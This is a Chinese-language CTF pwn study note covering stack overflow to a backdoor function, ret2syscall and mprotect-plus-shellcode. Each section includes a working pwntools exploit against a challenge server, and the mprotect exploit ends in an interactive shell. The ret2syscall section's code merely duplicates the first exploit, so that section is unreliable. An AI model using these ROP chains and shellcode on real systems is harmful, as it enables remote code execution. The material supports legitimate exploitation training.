
- [[#思考过程：|思考过程：]]
- [[#【攻击方法：栈溢出+后门函数】|【攻击方法：栈溢出+后门函数】]]
	- [[#【攻击方法：栈溢出+后门函数】#elf关键信息|elf关键信息]]
	- [[#【攻击方法：栈溢出+后门函数】#溢出点：|溢出点：]]
	- [[#【攻击方法：栈溢出+后门函数】#后门函数|后门函数]]
	- [[#【攻击方法：栈溢出+后门函数】#exp：|exp：]]
	- [[#【攻击方法：栈溢出+后门函数】#自己的总结|自己的总结]]
- [[#【攻击方法：ret2syscall】|【攻击方法：ret2syscall】]]
	- [[#【攻击方法：ret2syscall】#exp|exp]]
- [[#【攻击方法：mprotect+shellcode】|【攻击方法：mprotect+shellcode】]]
	- [[#【攻击方法：mprotect+shellcode】#原函数|原函数]]
	- [[#【攻击方法：mprotect+shellcode】#寻找系统页|寻找系统页]]
	- [[#【攻击方法：mprotect+shellcode】#exp|exp]]


# 思考过程：

![微信图片_20260627121557_445_36.jpg](<../content/binary/pwn新学习方案知识库/图片/微信图片_20260627121557_445_36.jpg>)




# 【攻击方法：栈溢出+后门函数】
所属原语：任意地址写+控制流劫持
原语链：任意地址写（栈溢出写返回地址）-> 控制流劫持（ROP调用后门函数get_secret）
绕过的防护：NX
依赖的知识：栈结构
前提条件：无canary防护
关键难点：能想到找后门

## elf关键信息
静态编译，partial RELRO，只有NX保护，32位，没有system函数，没有/bin/sh字符串

## 溢出点：
![Pasted image 20260627122555.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260627122555.png>)

## 后门函数
![Pasted image 20260627122719.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260627122719.png>)
![Pasted image 20260627122746.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260627122746.png>)

## exp：

```python
from pwn import *
context.log_level = 'debug'

r=remote("511424fa1a96b2445560d3d2.tcp-ctf2.dasctf.com", 9999, ssl=True)
e=ELF('./a')

get_flag=e.symbols['get_secret']
printf=e.symbols['printf']
exit_f=e.symbols['exit']
flag=0x80ECA2D

payload=cyclic(0x2d)+p32(get_flag)+p32(printf)+p32(exit_f)+p32(flag)
r.sendline(payload)

r.recv()

```

## 自己的总结

1，每次做pwn题前先查看一下main函数周围的函数，看看是否存在有用的函数
2，在构造payload时，最后的ROP的返回地址最好写exit，让程序正常退出




# 【攻击方法：ret2syscall】
所属原语：任意地址写
原语链：任意地址写（栈溢出写返回地址）-> 构造ROP输入/bin/sh -> 构造ROP执行int0x80调用eax=11
绕过的防护：NX
依赖的知识：栈结构 + 32位下的系统调用号 + ROP链构造
前提条件：有pop eax和pop ebx,ecx,edx的gadgets链
关键难点：合理构造ROP确保一次栈溢出就可以执行系统调用

## exp

```python
from pwn import *
context.log_level = 'debug'

r=remote("511424fa1a96b2445560d3d2.tcp-ctf2.dasctf.com", 9999, ssl=True)
e=ELF('./a')

get_flag=e.symbols['get_secret']
printf=e.symbols['printf']
exit_f=e.symbols['exit']
flag=0x80ECA2D

payload=cyclic(0x2d)+p32(get_flag)+p32(printf)+p32(exit_f)+p32(flag)
r.sendline(payload)

r.recv()
```


# 【攻击方法：mprotect+shellcode】



---
## 攻击流程

### 1. **栈溢出覆盖返回地址**

### 2. **调用mprotect修改内存权限**

### 3. **调用gets读入shellcode**

### 4. **发送shellcode触发**

---






所属原语：任意地址写
原语链：任意地址写（栈溢出写返回地址）-> 构造ROP输入/bin/sh -> 构造ROP执行int0x80调用eax=11
绕过的防护：NX
依赖的知识：栈结构 + 32位下的系统调用号 + ROP链构造
前提条件：程序中有mprotect函数
关键难点：合理构造ROP确保一次栈溢出就可以执行系统调用

## 原函数

int mprotect(void \*addr, size_t len, int prot);

addr：需要修改权限的内存区域的起始地址，必须是系统页大小（通常为4KB）的整数倍
len：内存区域的长度（字节），系统会自动将其向上取整位页大小的整数倍
prot：制定新的内存访问权限（二级制100为可读，010为可写，111为可读可写可执行）

返回值：成功时为0，失败为1


## 寻找系统页

- 要求：十六进制后三个是000

用readelf来找：readelf -S 程序名
![Pasted image 20260627125546.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260627125546.png>)

可以把.got.plt修改为shellcode

## exp

```python
from pwn import *
context.log_level = 'debug'

r=remote("511424fa1a96b2445560d3d2.tcp-ctf2.dasctf.com", 9999, ssl=True)
e=ELF('./a')
mprotect = e.symbols["mprotect"]
gets = e.symbols["gets"]

memory = 0x80eb000
shellcode = asm(shellcraft.sh())
pop_edx_ecx_ebx_ret = 0x806fcf0 # 用于清理栈

payload = b'a' * 0x2d
payload += p32(mprotect) + p32(pop_edx_ecx_ebx_ret) + p32(memory) + p32(0x1000) + p32(0x7)
payload += p32(gets) + p32(memory) + p32(memory)

r.sendline(payload)
r.sendline(shellcode)

r.interactive()
```